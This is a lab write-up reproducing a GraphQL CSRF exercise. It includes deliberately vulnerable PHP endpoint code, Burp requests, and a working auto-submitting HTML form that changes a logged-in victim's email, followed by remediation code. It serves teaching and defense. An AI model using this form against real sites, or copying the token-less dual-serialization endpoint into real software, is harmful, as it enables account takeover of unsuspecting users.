# Performing CSRF exploits over GraphQL

## 1. Origin and objective

This local lab reproduces PortSwigger's [Performing CSRF exploits over GraphQL lab](https://portswigger.net/web-security/graphql/lab-graphql-csrf-via-graphql-api).

The objective is to change the authenticated user's email by storing an HTML CSRF exploit on the Exploit Server and delivering it to the victim.

## 2. Build and start the lab

Open a terminal in the directory containing `docker-compose.yml` for the GraphQL topic:

```powershell
docker compose up --build -d
```

Open the main lab:

```text
http://localhost:8403
```

Open the local Exploit Server:

```text
http://localhost:8404
```

Default credentials:

```text
wiener:peter
```

Stop the topic:

```powershell
docker compose down
```

### Why is a local Exploit Server required?

This repository reproduces the same workflow with the `lab-03-exploit-server` service. The container stores the HTML and then submits the form fields over the Docker network with the simulated victim's cookie. It does not connect to PortSwigger's external service.

## 3. Root cause and vulnerable source-code analysis

The GraphQL endpoint processes the normal JSON request from **My account**, but it also accepts the same mutation through `application/x-www-form-urlencoded` without requiring a CSRF token. This distinction is important: JSON is the application's normal request format, while form-urlencoded is an alternative serialization that an attacker can create with a cross-origin HTML form.

There are two data layers to distinguish in the request:

- **HTTP `Content-Type`**: `application/x-www-form-urlencoded`. This is the format of the entire body submitted by the HTML form.
- **The `variables` field**: contains a JSON string such as `{"input":{"email":"new1@gmail.com"}}`. This JSON is only the value of one form field and is URL-encoded in the body; it does not make the request `application/json`.

### 3.1.1. Why is form-urlencoded a CSRF primitive?

`application/x-www-form-urlencoded` **is not, by itself, proof of CSRF**. It becomes a CSRF primitive when combined with the following conditions:

1. The browser allows an HTML form to send a cross-origin `POST` with this content type.
2. The request does not need JavaScript to read the response, so the Same-Origin Policy does not prevent the request from being sent.
3. The browser automatically attaches the victim's session cookie when the cookie policy permits it.
4. The server accepts the request and executes a state-changing mutation.
5. The server does not require a CSRF token or validate a trusted origin.

In this lab, the My account page sends the normal request as `application/json`. An attacker cannot use a normal HTML form to set an arbitrary JSON body, but can serialize the same data into the three form fields `query`, `operationName`, and `variables`. Because the endpoint accepts both serializations, the cross-origin form still reaches the same `changeEmail` mutation.

Therefore, seeing a form-urlencoded header is not enough. Complete evidence requires the entire data flow: the attacker's form sends the request, the browser attaches the victim's session, the server decodes `variables`, the resolver writes to the database, and the victim's email actually changes.

Related source files:

- [`app/api.php`](app/api.php)
- [`app/account.php`](app/account.php)
- [`exploit-server/app/index.php`](exploit-server/app/index.php)
- [`exploit-server/app/deliver.php`](exploit-server/app/deliver.php)

### 3.1. The endpoint accepts two serializations without a CSRF token

In [`app/api.php`](app/api.php), the server authenticates the request using the session but does not verify that the request originated from the legitimate application. The code accepts both the normal JSON request and a form-urlencoded request:

```php
$user = current_username();

if ($user === null) {
    http_response_code(401);
    // Return an authentication error.
}

$contentType = strtolower((string) ($_SERVER['CONTENT_TYPE'] ?? ''));
$isJsonRequest = str_starts_with($contentType, 'application/json');

if ($isJsonRequest) {
    $payload = json_decode(
        (string) file_get_contents('php://input'),
        true
    ) ?: [];
    $query = (string) ($payload['query'] ?? '');
    $vars = is_array($payload['variables'] ?? null)
        ? $payload['variables']
        : [];
} else {
    // Vulnerable behavior: simple form requests are also accepted.
    $query = (string) ($_POST['query'] ?? '');
    $vars = json_decode(
        (string) ($_POST['variables'] ?? '{}'),
        true
    ) ?: [];
}
```

For JSON, the server reads the entire body from `php://input`. For form-urlencoded input, PHP exposes the fields through `$_POST`. Both branches reach the same state-changing resolver, but there is no synchronizer token, signed double-submit token, or mandatory `Origin`/`Referer` validation.

### 3.2. The state-changing mutation writes the email to the database

After validating the mutation and the email format, the code updates the email:

```php
$all = users();
$all[$user]['email'] = $email;
save_users($all);

if (!$isJsonRequest) {
    file_put_contents(SOLVED_FILE, 'solved');
}
```

`$all[$user]['email'] = $email` is the state-changing sink. If the browser sends the session cookie with a cross-site request, the attacker can change the email in the victim's authenticated context.

### 3.3. Why can an HTML form send the request?

An HTML form can send a `POST` to another origin without JavaScript reading the response. In this lab, the submitted fields are:

```text
query
operationName
variables
```

The application's normal request uses `application/json`, but the endpoint also accepts `application/x-www-form-urlencoded`. Therefore, the attacker does not need a cross-origin JSON `fetch()`; a simple HTML form is enough. The browser submits the form cross-origin without exposing the response. The server receives the form body and then `json_decode()`s the value of the `variables` field.

Again, the two data layers are:

- **HTTP `Content-Type`**: `application/x-www-form-urlencoded` in the exploit request.
- **The `variables` field**: a JSON string inside the form body, for example `{"input":{"email":"csrf-attacker@example.com"}}`.

Example raw request after the browser encodes the form:

```http
POST /graphql/v1 HTTP/1.1
Content-Type: application/x-www-form-urlencoded

query=mutation+changeEmail%28%24input%3A+ChangeEmailInput%21%29+%7B+changeEmail%28input%3A+%24input%29+%7B+email+%7D+%7D&operationName=changeEmail&variables=%7B%22input%22%3A%7B%22email%22%3A%22new1%40gmail.com%22%7D%7D
```

After PHP reads the `variables` form field, its value is decoded as JSON:

```json
{"input":{"email":"new1@gmail.com"}}
```

### 3.4. Data flow

```mermaid
flowchart LR
    A["Attacker HTML"] --> B["Local Exploit Server"]
    B -->|Deliver exploit| C["POST form-urlencoded /graphql/v1"]
    C --> D["Victim session cookie"]
    D --> E["GraphQL changeEmail mutation"]
    E --> F["Update wiener email"]
    F --> G["Lab solved banner"]
```

## 4. Step-by-step reproduction

### Step 1 - Log in as the victim and observe the baseline request

Open:

```text
http://localhost:8403/login.php
```

Log in with:

```text
wiener:peter
```

Open **My account**, enter `new1@gmail.com` as the new email, and submit the form. In Burp HTTP history, observe the application's baseline request:

```http
POST /graphql/v1 HTTP/1.1
Content-Type: application/json

{
  "query": "mutation changeEmail($input: ChangeEmailInput!) { changeEmail(input: $input) { email } }",
  "operationName": "changeEmail",
  "variables": {
    "input": {
      "email": "new1@gmail.com"
    }
  }
}
```

![My account email update interface](assets/step-01-account-ui.png)

Standard JSON request in Burp:

![Standard JSON request for the changeEmail mutation](assets/step-01-json-request.png)

This request uses `application/json`, invokes the `changeEmail` mutation, and carries `wiener`'s session. It proves that the email-change functionality works, but it does not yet prove CSRF because the request was sent by the legitimate application and there is no cross-origin attacker yet.

**Purpose:** Establish the application's baseline behavior and identify the legitimate request format.

**Analysis:** The visible UI exposes only an email field. JavaScript serializes the mutation and variables into JSON before sending the request.

### Step 2 - Confirm that the mutation can be replayed

Send the JSON update request to Burp Repeater and change only the email inside `variables`:

```text
{"query":"mutation changeEmail($input: ChangeEmailInput!) { changeEmail(input: $input) { email } }","operationName":"changeEmail","variables":{"input":{"email":"second@example.com"}}}
```

The server accepts the replayed request with the same session cookie. There is no CSRF token binding the request to a trusted origin.

**Purpose:** Determine whether the mutation can be replayed outside the normal UI flow.

**Analysis:** If changing only the email still updates the account, the mutation is not bound to a form-specific nonce or token. This is necessary evidence for a CSRF investigation, but it is not conclusive because the request is still being sent manually from the same authenticated session.

![Replayed changeEmail mutation accepted by the server](assets/step-02-replay-mutation.png)

### Step 3 - Change the serialization from JSON to form-urlencoded

Keep the mutation and session context unchanged, but change how the request is serialized. Send the following request:

```http
POST /graphql/v1 HTTP/1.1
Content-Type: application/x-www-form-urlencoded

query=mutation+changeEmail%28%24input%3A+ChangeEmailInput%21%29+%7B+changeEmail%28input%3A+%24input%29+%7B+email+%7D+%7D&operationName=changeEmail&variables=%7B%22input%22%3A%7B%22email%22%3A%22test%40example.com%22%7D%7D
```

After the form is decoded, the value of the `variables` field is:

```json
{"input":{"email":"test@example.com"}}
```

If the server still accepts this request, the endpoint has a second input path in addition to the normal JSON request. This path can be represented by an HTML form.

![Successful form-urlencoded changeEmail request and response](assets/step-03-form-urlencoded.png)

**Purpose:** Test the second input serialization that an attacker can create with an HTML form.

**Analysis:** The request invokes the same mutation with the same session, but the body has changed from JSON to form-urlencoded. If the server accepts it, the attacker does not need a cross-origin JSON fetch or permissive CORS; a simple HTML form can provide all input required by the resolver.

### Step 4 - Create a cross-site request

The core exploit is an HTML form that submits to the GraphQL endpoint:

```html
<form action="http://localhost:8403/graphql/v1" method="POST">
  <input type="hidden" name="query" value="mutation changeEmail($input: ChangeEmailInput!) { changeEmail(input: $input) { email } }">
  <input type="hidden" name="operationName" value="changeEmail">
<input type="hidden" name="variables" value='{"input":{"email":"csrf-attacker@example.com"}}'>
</form>
<script>
    document.forms[0].submit();
</script>
```

This payload uses a form because the browser permits cross-origin form submission without allowing JavaScript to read the response. When the request reaches the lab, the victim's session cookie is attached and the server uses it to identify `$user`. The `variables` value is still JSON, but the complete HTTP body is form-urlencoded.

The CSRF PoC can be generated from the request in Burp to create the form payload:

![Generating a CSRF PoC with Burp Engagement tools](assets/step-04-generate-csrf-poc.png)

**Purpose:** Convert the confirmed request into an HTML proof of concept that can be sent from the attacker's origin.

**Analysis:** The CSRF PoC does not need to read the response. It only needs to submit the correct mutation fields; the browser controls whether cookies are attached according to its cookie policy. This is why the Same-Origin Policy does not prevent CSRF by itself.

### Step 5 - Store the exploit on the local Exploit Server

Open:

```text
http://localhost:8404
```

Paste the HTML into the **Exploit HTML** field and select **Store exploit**. This simulates PortSwigger's Exploit Server storage workflow.

![Exploit HTML on the local Exploit Server](assets/step-05-exploit-server.png)

Storing the exploit separates the attacker origin from the lab origin. When the victim visits or is delivered the exploit, the form still sends the request to the lab without needing permission to read the response.

**Purpose:** Place the malicious HTML on an independent origin, similar to PortSwigger's Exploit Server.

**Analysis:** The exploit only needs to submit the mutation. It does not need to exfiltrate the response.

### Step 6 - Deliver the exploit to the victim

Select **Deliver exploit to victim**.

The local Exploit Server parses the hidden inputs and creates a POST request to:

```text
http://lab-03-csrf-graphql/graphql/v1
```

The request is sent with the following cookie:

```text
lab_session=victim-session
```

The lab container recognizes this cookie as `wiener`'s session, executes the mutation, and returns the new email. The main lab displays the **Lab solved** banner.

![Exploit delivered to the simulated victim](assets/step-06-delivery-success.png)

The local Exploit Server sends the form-urlencoded request with a simulated `wiener` session cookie. The successful response shows that the request passed authentication and reached the state-changing mutation instead of being rejected.

**Purpose:** Simulate the victim receiving and executing the exploit in an authenticated context.

**Analysis:** The attacker does not need the victim's password. The browser session is enough for the server to authorize the state change.

### Step 7 - Verify the change

Open:

```text
http://localhost:8403/account.php
```

The account email is now:

```text
csrf-attacker@example.com
```
This is the final proof of CSRF in the lab: the attacker does not need `wiener`'s password, but still causes the server to use `wiener`'s session cookie to write a new email to the database.

**Purpose:** Verify the server-side impact and confirm that the victim's data changed.

**Analysis:** The email change confirms the complete attack chain: cross-origin form submission, victim-session authentication, mutation execution, and database modification.

![Wiener's email changed after the CSRF attack](assets/step-07-email-changed.png)


## 5. Secure reference and remediation

Compare the vulnerable implementation with [`secure-reference/api.php`](secure-reference/api.php).

### 5.1. Require a session-bound CSRF token

The server should generate a random token when the session is created and validate it at the mutation boundary:

```php
if (!hash_equals(
    (string) ($_SESSION['csrf'] ?? ''),
    (string) ($_SERVER['HTTP_X_CSRF_TOKEN'] ?? '')
)) {
    http_response_code(403);
    exit('CSRF validation failed');
}
```

The token must be bound to the current session and must not be accepted merely because the client supplied an arbitrary value.

### 5.2. Validate the content type as defense in depth

```php
if ($_SERVER['CONTENT_TYPE'] !== 'application/json') {
    http_response_code(415);
    exit('JSON required');
}
```

Checking `Content-Type` alone is not a complete CSRF defense. However, rejecting the simple-form content type removes the primitive used by this lab.

### 5.3. Cookie and origin policy

Configure the session cookie with `SameSite=Lax` or `SameSite=Strict` where compatible. You can also validate `Origin` and `Referer` as defense in depth, but they should not be the only defense.

## 6. Prevention checklist

- Use a synchronizer token or a signed double-submit token.
- Configure the session cookie with `SameSite=Lax` or `Strict`.
- Validate `Origin` and `Referer` on the server.
- Do not allow state-changing GraphQL mutations to operate as simple form submissions.
- Perform CSRF validation at the mutation boundary.
- Keep authentication and authorization independent from CSRF validation.
